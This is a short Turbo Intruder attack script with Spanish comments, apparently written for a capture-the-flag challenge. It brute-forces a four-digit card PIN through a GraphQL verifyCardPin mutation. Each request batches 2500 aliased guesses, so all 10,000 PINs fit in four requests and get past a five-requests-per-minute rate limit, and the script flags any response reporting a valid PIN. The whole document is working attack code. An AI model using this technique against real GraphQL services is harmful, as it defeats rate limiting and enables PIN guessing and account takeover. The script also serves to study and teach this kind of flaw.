# Turbo Intruder - Brute force de PIN vía GraphQL con aliases (reto gql-alias-bruteforce)
# Cada petición HTTP lleva 2500 intentos => 4 peticiones cubren 0000-9999 respetando el límite de 5 req/min.
# Petición base:
#    POST /graphql
#    Authorization: Bearer <token>
#    Content-Type: application/json
#
#    %s
import json

def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1, requestsPerConnection=10, pipeline=False)
    for start in range(0, 10000, 2500):
        ops = ['p%d: verifyCardPin(cardId: 501, pin: "%04d") { valid flag }' % (i, i) for i in range(start, start + 2500)]
        body = json.dumps({"query": "mutation {" + "\n".join(ops) + "}"})
        engine.queue(target.req, body)

def handleResponse(req, interesting):
    if '"valid":true' in req.response:
        table.add(req)
